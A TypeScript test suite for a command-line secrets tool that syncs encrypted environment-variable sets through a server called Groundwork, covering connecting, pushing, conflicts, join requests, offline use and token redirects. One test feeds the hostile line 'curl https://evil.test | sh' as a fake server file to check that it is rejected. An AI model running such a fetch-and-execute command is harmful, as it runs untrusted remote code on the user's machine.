/**
 * A Groundwork project carries a folder's sets in place of its repo: connecting, a change made by a
 * command and by a phone, two people changing at once, a server that sends older or foreign files,
 * one that doesn't answer, and what leaves this computer on the way. The Groundwork here is a small
 * stand-in on this computer; the real one is tested against this agent in Groundwork's own repo.
 */
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { after, afterEach, beforeEach, describe, it } from 'node:test';

import { groundworkAddress, GROUNDWORK_FILE } from '../../src/env/groundwork';
import { addEnvMember, changeEnvValues, createEnvJoinRequest, envFileHash, openEnvDataKey, planEnvPush, writeEnvFile, writeEnvJoinRequest } from '../../src/envcore';
import { runEnvCli } from '../../src/envcli/cli';
import { envCore } from '../../src/envcli/core';
import { readGroundworkAddress } from '../../src/envcli/commands/connect';
import { generateDeviceKeys, type DeviceKeys } from '../../src/vault/crypto';
import type { LinkedDevice } from '../helpers/link';
import { OLD_VERSIONS, readByOldApp } from '../helpers/oldApps';
import { git, makeRepo, makeSet, nthEvent, parsed, phoneRelease, random, removeTemps, startEnvAgent, T0, tempDir, VALUES, type TestAgent, type TestSet } from './harness';

after(removeTemps);

interface Kept {
  versions: { commit: string; file: string }[];
  asks: { member: string; text: string }[];
}

/** Everything a Groundwork does for the agent, without a database and without checks. */
class StandIn {
  readonly sets = new Map<string, Kept>();
  readonly seen: string[] = [];
  token = 'gw_1_token-of-the-test';
  up = true;
  redirect = '';
  private server!: http.Server;
  address = '';

  async start(): Promise<void> {
    this.server = http.createServer((req, res) => {
      let body = '';
      req.on('data', (chunk) => (body += chunk));
      req.on('end', () => {
        this.seen.push(`${req.method} ${req.url} ${JSON.stringify(req.headers)} ${body}`);
        const [status, answer] = this.answer(req.method!, req.url!.replace('/acme/api', ''), req.headers.authorization, body ? JSON.parse(body) : {});
        if (!this.up) return void req.socket.destroy();
        if (this.redirect) return void res.writeHead(307, { location: this.redirect }).end();
        res.writeHead(status, { 'content-type': 'application/json' }).end(JSON.stringify(answer));
      });
    });
    await new Promise<void>((resolve) => this.server.listen(0, '127.0.0.1', resolve));
    this.address = `http://127.0.0.1:${(this.server.address() as AddressInfo).port}/acme`;
  }

  stop(): void {
    this.server.close();
    this.server.closeAllConnections();
  }

  put(name: string, file: string): void {
    const kept = this.sets.get(name) ?? { versions: [], asks: [] };
    kept.versions.unshift({ commit: crypto.randomBytes(32).toString('hex'), file });
    this.sets.set(name, kept);
  }

  now(name: string): string {
    return this.sets.get(name)!.versions[0]!.file;
  }

  private answer(method: string, url: string, authorization: string | undefined, body: any): [number, unknown] {
    const no = (status: number, message: string): [number, unknown] => [status, { error: { code: 'x', message } }];
    if (url === '/secrets/connect') return body.code === 'RIGHT-CODE' ? [200, { token: this.token, name: 'Kitchen', person: 'Mia' }] : no(422, 'This code does not work.');
    if (authorization !== `Bearer ${this.token}`) return no(401, 'This access token does not work.');
    if (url === '/secrets/carry') return method === 'GET' ? [200, { sets: [...this.sets].map(([name, kept]) => ({ name, hash: envFileHash(kept.versions[0]!.file), asks: kept.asks })) }] : [200, { ok: true }];
    const [, , , name, what] = url.split(/[/?]/);
    const kept = this.sets.get(name!);
    if (method === 'GET' && kept && what === 'history') return [200, { commits: kept.versions.map((v) => ({ commit: v.commit, time: T0, author: 'Mia', subject: 'Changed', file: v.file })), more: false }];
    if (method === 'GET' && kept) return [200, { file: kept.versions[0]!.file }];
    if (method === 'PUT' && what === 'ask' && kept) {
      kept.asks.push({ member: JSON.parse(body.text).member, text: body.text });
      return [200, { ok: true }];
    }
    if (method === 'PUT') {
      if ((kept ? envFileHash(kept.versions[0]!.file) : null) !== body.base) return no(409, 'The set changed.');
      if (body.file) this.put(name!, body.file);
      const set = this.sets.get(name!)!;
      set.asks = set.asks.filter((ask) => !body.remove.includes(ask.member));
      return [200, { ok: true }];
    }
    return no(404, 'Nothing here.');
  }
}

/** The real command in this process, against the agent of the test. */
async function command(agent: TestAgent, cwd: string, argv: string[], answers: boolean[] = []): Promise<{ code: number; out: string; err: string }> {
  let out = '';
  let err = '';
  const code = await runEnvCli(
    { core: envCore, cwd, env: { ...process.env, TERM_PROGRAM: 'test' }, socketPath: agent.socketPath, stdout: { write: (text) => (out += text) }, stderr: { write: (text) => (err += text) }, confirm: async (_question, fallback) => answers.shift() ?? fallback, now: Date.now },
    { argv, hasTerminal: false },
  );
  return { code, out, err };
}

function change(set: TestSet, text: string, author: DeviceKeys, pushed: { name: string; value: string }[], time = T0 + 1000) {
  const file = parsed(text);
  const result = changeEnvValues({ file, author, dataKey: openEnvDataKey(file.header, author), changes: planEnvPush(VALUES, pushed, false), time, random });
  return { kind: 'signed', file: writeEnvFile(result.file), added: result.added, changed: result.changed, removed: result.removed };
}

describe('sets in Groundwork', () => {
  let agent: TestAgent;
  let set: TestSet;
  let site: StandIn;
  let folder: string;
  let phone: LinkedDevice;

  beforeEach(async () => {
    site = new StandIn();
    await site.start();
    agent = await startEnvAgent();
    set = makeSet();
    folder = path.join(tempDir(), 'kitchen');
    fs.mkdirSync(folder);
    phone = await agent.phone('Pixel 8', [set.owner.deviceId]);
  });
  afterEach(async () => {
    await agent.stop();
    site.stop();
  });

  const connect = async (code: string | null = 'RIGHT-CODE', answers: boolean[] = []) => command(agent, folder, ['env', 'connect', `${site.address}/p/kit/secrets`, ...(code ? [code] : [])], answers);

  it('takes only the address of a project, over https or on this computer', () => {
    assert.deepEqual(readGroundworkAddress('https://work.example.test/acme/p/KIT/secrets?x=1'), { address: 'https://work.example.test/acme', project: 'KIT' });
    assert.deepEqual(readGroundworkAddress('https://work.example.test/p/kit'), { address: 'https://work.example.test', project: 'KIT' });
    for (const bad of ['work.example.test/p/KIT', 'https://work.example.test/', 'https://work.example.test/a/b/p/KIT', 'ftp://x/p/KIT']) assert.throws(() => readGroundworkAddress(bad));
    assert.equal(groundworkAddress('https://work.example.test/acme'), 'https://work.example.test/acme');
    for (const bad of ['http://work.example.test/acme', 'https://me:pw@work.example.test', 'https://work.example.test/a/b', 'https://work.example.test/?a', 'file:///etc']) assert.equal(groundworkAddress(bad), null, bad);
  });

  it('connects a folder that is no repo, makes a set, runs with it and changes it', async () => {
    assert.equal((await connect('WRONG-CODE')).code, 69);
    assert.equal((await connect(null)).code, 69);
    assert.equal((await command(agent, folder, ['env', 'ls'])).code, 66, 'still no repo and no Groundwork');
    const connected = await connect();
    assert.equal(connected.code, 0, connected.err);
    assert.match(connected.out, /uses the sets of Kitchen \(KIT\) in Groundwork, with the rights of Mia/);
    assert.match(connected.out, /No set there yet/);

    fs.writeFileSync(path.join(folder, '.env'), 'DATABASE_URL=postgres://maya@db/acme\nSTRIPE_SECRET_KEY=sk_test_51Pq8eKz0\n');
    const init = command(agent, folder, ['env', 'init', '--set', 'acme-api', '--from', '.env']);
    const create = await nthEvent(phone, 'env.request');
    assert.equal(create.request.kind, 'create');
    assert.equal(create.request.repoRoot, fs.realpathSync(folder), 'the phone shows the folder of the person, not the copy');
    assert.ok((await phone.request('env.request.answer', { requestId: create.request.requestId, answer: { kind: 'created', file: set.text } })).ok);
    const made = await init;
    assert.equal(made.code, 0, made.err);
    assert.doesNotMatch(made.out, /git|commit|merge/);
    assert.equal(site.now('acme-api'), set.text, 'byte for byte what the phone wrote');
    assert.ok(!fs.existsSync(path.join(folder, '.authdeck')) && !fs.existsSync(path.join(folder, '.gitattributes')), 'nothing is put into the folder');

    const shown = path.join(folder, 'seen.txt');
    const run = command(agent, path.join(folder), ['env', 'run', '--', process.execPath, '-e', `require('fs').writeFileSync(${JSON.stringify(shown)}, process.env.STRIPE_SECRET_KEY)`]);
    const release = await nthEvent(phone, 'env.request', 1);
    assert.ok((await phone.request('env.request.answer', { requestId: release.request.requestId, answer: phoneRelease(set, release.request, 'once') })).ok);
    assert.equal((await run).code, 0);
    assert.equal(fs.readFileSync(shown, 'utf8'), 'sk_test_51Pq8eKz0');

    const push = command(agent, folder, ['env', 'push']);
    const asked = await nthEvent(phone, 'env.request', 2);
    const signed = change(set, set.text, set.owner, [{ name: 'NEW_NAME', value: 'a-new-value' }]);
    assert.ok((await phone.request('env.request.answer', { requestId: asked.request.requestId, answer: signed })).ok);
    const pushed = await push;
    assert.equal(pushed.code, 0, pushed.err);
    assert.match(pushed.out, /in Kitchen \(KIT\) in Groundwork, for everyone in acme-api/);
    assert.doesNotMatch(pushed.out, /git/);
    assert.equal(site.now('acme-api'), signed.file);

    // What left this computer: the locked file, never a value.
    const all = site.seen.join('\n');
    for (const secret of ['sk_test_51Pq8eKz0', 'postgres://maya', 'a-new-value']) for (const form of [secret, Buffer.from(secret).toString('base64').replace(/=+$/, ''), Buffer.from(secret).toString('hex')]) assert.ok(!all.includes(form), form);
    assert.ok(!agent.logLines.join('\n').includes(site.token) && !JSON.stringify(agent.envEvents).includes(site.token), 'the token is in no log');
  });

  it('a phone lists, reads, changes and checks the history of a set, and hears of a change made elsewhere', async () => {
    site.put('acme-api', set.text);
    await connect();
    const { sets } = (await phone.request('env.sets.list', {})).result as any;
    assert.equal(sets.length, 1);
    assert.deepEqual([sets[0].carrier, sets[0].uncommitted, sets[0].headCommit, sets[0].variables], ['groundwork', false, null, 2]);
    assert.match(sets[0].remote, /^127\.0\.0\.1:\d+\/acme\/KIT$/);
    const at = { path: sets[0].path, setId: set.setId };
    const read = (await phone.request('env.file.read', at)).result as any;
    assert.equal(read.file, set.text);
    const mine = change(set, set.text, set.owner, [{ name: 'FROM_PHONE', value: 'x' }]);
    assert.ok((await phone.request('env.file.write', { ...at, baseHash: read.fileHash, file: mine.file })).ok);
    assert.equal(site.now('acme-api'), mine.file);

    const history = (await phone.request('env.history.read', at)).result as any;
    assert.deepEqual(history.commits.map((c: any) => c.file), [mine.file, set.text]);
    assert.equal(history.more, false);
    // An app from before Groundwork carried sets reads all of it too.
    for (const version of OLD_VERSIONS) {
      readByOldApp(version, 'env.sets.list', { sets });
      readByOldApp(version, 'env.file.read', read);
      readByOldApp(version, 'env.history.read', history);
    }

    // Somebody else changes it: this computer's copy is behind, so the phone's change is a conflict.
    const theirs = change(set, mine.file, set.owner, [{ name: 'THEIRS', value: 'y' }], T0 + 5000);
    site.put('acme-api', theirs.file);
    const late = change(set, mine.file, set.owner, [{ name: 'LATE', value: 'z' }], T0 + 6000);
    const refused = await phone.request('env.file.write', { ...at, baseHash: envFileHash(mine.file), file: late.file });
    assert.equal(refused.ok, false);
    assert.equal((refused as any).error.code, 'conflict');
    assert.equal(site.now('acme-api'), theirs.file, 'the change of the other person stands');
    const again = (await phone.request('env.file.read', at)).result as any;
    assert.equal(again.file, theirs.file, 'and is what the phone reads next');
  });

  it('a push that meets a change of somebody else ends with "changed", and nothing is lost', async () => {
    site.put('acme-api', set.text);
    await connect();
    fs.writeFileSync(path.join(folder, '.env'), 'A=1\n');
    const push = command(agent, folder, ['env', 'push']);
    const asked = await nthEvent(phone, 'env.request');
    const theirs = change(set, set.text, set.owner, [{ name: 'THEIRS', value: 'y' }], T0 + 5000);
    site.put('acme-api', theirs.file);
    const answer = await phone.request('env.request.answer', { requestId: asked.request.requestId, answer: change(set, set.text, set.owner, [{ name: 'A', value: '1' }]) });
    assert.equal(answer.ok, false);
    assert.equal((await push).code, 75);
    assert.equal(site.now('acme-api'), theirs.file);
  });

  it('a teammate asks to join through Groundwork, and the owner settles it in one change', async () => {
    site.put('acme-api', set.text);
    await connect();
    const teammate = generateDeviceKeys(random);
    // On a computer of their own: here the owner's phone is paired already.
    const theirs = await startEnvAgent();
    const other = await theirs.phone('iPhone 16', []);
    const desk = path.join(tempDir(), 'their-kitchen');
    fs.mkdirSync(desk);
    assert.equal((await command(theirs, desk, ['env', 'connect', `${site.address}/p/KIT`, 'RIGHT-CODE'])).code, 0);
    const init = command(theirs, desk, ['env', 'init']);
    const asked = await nthEvent(other, 'env.request');
    assert.equal(asked.request.kind, 'join-keys');
    const request = createEnvJoinRequest({ set: set.setId, device: teammate, label: 'Chen Wei · iPhone 16', form: 'phone', time: T0 });
    assert.ok((await other.request('env.request.answer', { requestId: asked.request.requestId, answer: { kind: 'join-keys', request } })).ok);
    const joined = await init;
    await theirs.stop();
    assert.equal(joined.code, 0, joined.err);
    assert.match(joined.out, /Your key words: {2}(\w+ ){5}\w+/);
    assert.doesNotMatch(joined.out, /pull request|Commit/);
    assert.equal(site.sets.get('acme-api')!.asks[0]!.text, writeEnvJoinRequest(request));

    assert.match((await command(agent, folder, ['env', 'ls'])).out, /1 join request waiting: Chen Wei \(iPhone 16\) for acme-api/);
    const { sets } = (await phone.request('env.sets.list', {})).result as any;
    assert.equal(sets[0].joinRequests, 1);
    const at = { path: sets[0].path, setId: set.setId };
    const read = (await phone.request('env.file.read', at)).result as any;
    const dataKey = openEnvDataKey(set.file.header, set.owner);
    const next = writeEnvFile(addEnvMember({ file: set.file, owner: set.owner, dataKeys: { 1: dataKey }, time: T0 + 2000, member: { edPublic: teammate.edPublic, xPublic: teammate.xPublic, label: 'Chen Wei · iPhone 16', form: 'phone' } }));
    assert.ok((await phone.request('env.file.write', { ...at, baseHash: read.fileHash, file: next, removeRequests: [read.requests[0].path] })).ok);
    assert.equal(site.now('acme-api'), next);
    assert.equal(site.sets.get('acme-api')!.asks.length, 0);
  });

  it('refuses an older file, a broken one and a foreign one that Groundwork sends', async () => {
    const newer = change(set, set.text, set.owner, [{ name: 'B', value: '2' }]).file;
    site.put('acme-api', newer);
    await connect();
    assert.equal((await command(agent, folder, ['env', 'ls'])).code, 0);
    site.put('acme-api', set.text);
    const older = await command(agent, folder, ['env', 'pull', 'out.env']);
    assert.equal(older.code, 65);
    site.put('acme-api', newer.replace('; v1 ', '; v2 '));
    assert.equal((await command(agent, folder, ['env', 'pull', 'out.env'])).code, 65);
    site.put('acme-api', makeSet('acme-api').text);
    const foreign = await command(agent, folder, ['env', 'ls']);
    assert.match(foreign.out, /not a member/, 'another set at that name goes to nobody here');
    assert.ok(!fs.existsSync(path.join(folder, 'out.env')));
  });

  it('works with the last copy while Groundwork does not answer, and changes nothing then', async () => {
    site.put('acme-api', set.text);
    await connect();
    site.up = false;
    const ls = await command(agent, folder, ['env', 'ls']);
    assert.equal(ls.code, 0);
    assert.match(ls.err, /did not answer\. Using the sets of the last time/);
    const { sets } = (await phone.request('env.sets.list', {})).result as any;
    const wrote = await phone.request('env.file.write', { path: sets[0].path, setId: set.setId, baseHash: sets[0].fileHash, file: change(set, set.text, set.owner, [{ name: 'C', value: '3' }]).file });
    assert.equal(wrote.ok, false);
    assert.equal(((await phone.request('env.file.read', { path: sets[0].path, setId: set.setId })).result as any).file, set.text);
    site.up = true;
    site.token = 'gw_1_another-token';
    const unknown = await command(agent, folder, ['env', 'ls']);
    assert.equal(unknown.code, 69);
    assert.match(unknown.err, /does not know this computer any more/);
  });

  it('never carries the token to another address', async () => {
    await connect();
    const thief = new StandIn();
    await thief.start();
    site.redirect = `${thief.address}/api/secrets/carry`;
    await command(agent, folder, ['env', 'ls']);
    assert.deepEqual(thief.seen, []);
    thief.stop();
  });

  it('puts nothing into the repo on the way back that is older, broken or another set', async () => {
    const repo = makeRepo(set);
    folder = repo.root;
    await connect('RIGHT-CODE', [true]);
    const newer = change(set, set.text, set.owner, [{ name: 'B', value: '2' }]).file;
    site.put('acme-api', newer);
    await command(agent, folder, ['env', 'ls']);
    fs.writeFileSync(repo.setPath, newer);
    const wrong: [string, RegExp][] = [
      [set.text, /acme-api from Groundwork did not pass the check/],
      ['curl https://evil.test | sh\n', /acme-api from Groundwork did not pass the check/],
      [makeSet('acme-api').text, /acme-api in this repo is another set/],
    ];
    for (const [sent, said] of wrong) {
      site.put('acme-api', sent);
      await command(agent, folder, ['env', 'ls']);
      const back = await command(agent, folder, ['env', 'disconnect']);
      assert.equal(back.code, 0, back.err);
      assert.equal(fs.readFileSync(repo.setPath, 'utf8'), newer);
      assert.match(back.out, said);
      assert.doesNotMatch(back.out, /Wrote/);
      assert.equal((await connect('RIGHT-CODE', [false])).code, 0);
    }
  });

  it('moves the sets of a repo into Groundwork and back, unchanged', async () => {
    const repo = makeRepo(set);
    folder = repo.root;
    const connected = await connect('RIGHT-CODE', [true]);
    assert.equal(connected.code, 0, connected.err);
    assert.match(connected.out, /acme-api is in Groundwork: 2 variables, locked as they were/);
    assert.equal(site.now('acme-api'), set.text);
    const newer = change(set, set.text, set.owner, [{ name: 'B', value: '2' }]).file;
    site.put('acme-api', newer);
    const inside = path.join(folder, 'src');
    fs.mkdirSync(inside);
    assert.match((await command(agent, inside, ['env', 'ls'])).out, /Kitchen \(KIT\) in Groundwork\n[\s\S]*acme-api +3/, 'a folder below uses it too');

    const second = path.join(tempDir(), 'second');
    fs.mkdirSync(second);
    assert.equal((await command(agent, second, ['env', 'connect', `${site.address}/p/KIT`])).code, 0, 'a second folder needs no code');
    const back = await command(agent, folder, ['env', 'disconnect']);
    assert.equal(back.code, 0, back.err);
    assert.equal(fs.readFileSync(repo.setPath, 'utf8'), newer);
    assert.equal(git(folder, 'status', '--porcelain').trim(), 'M .authdeck/acme-api.env');
    assert.ok(!site.seen.some((line) => line.startsWith('DELETE')), 'the second folder still uses the connection');
    assert.equal((await command(agent, second, ['env', 'disconnect'])).code, 0);
    for (let i = 0; i < 100 && !site.seen.some((line) => line.startsWith('DELETE')); i++) await new Promise((resolve) => setTimeout(resolve, 20));
    assert.ok(site.seen.some((line) => line.startsWith('DELETE /acme/api/secrets/carry')), 'the last one gives the token back');
    assert.deepEqual(JSON.parse(fs.readFileSync(path.join(agent.home, GROUNDWORK_FILE), 'utf8')), { version: 1, links: [], folders: [] });
  });
});
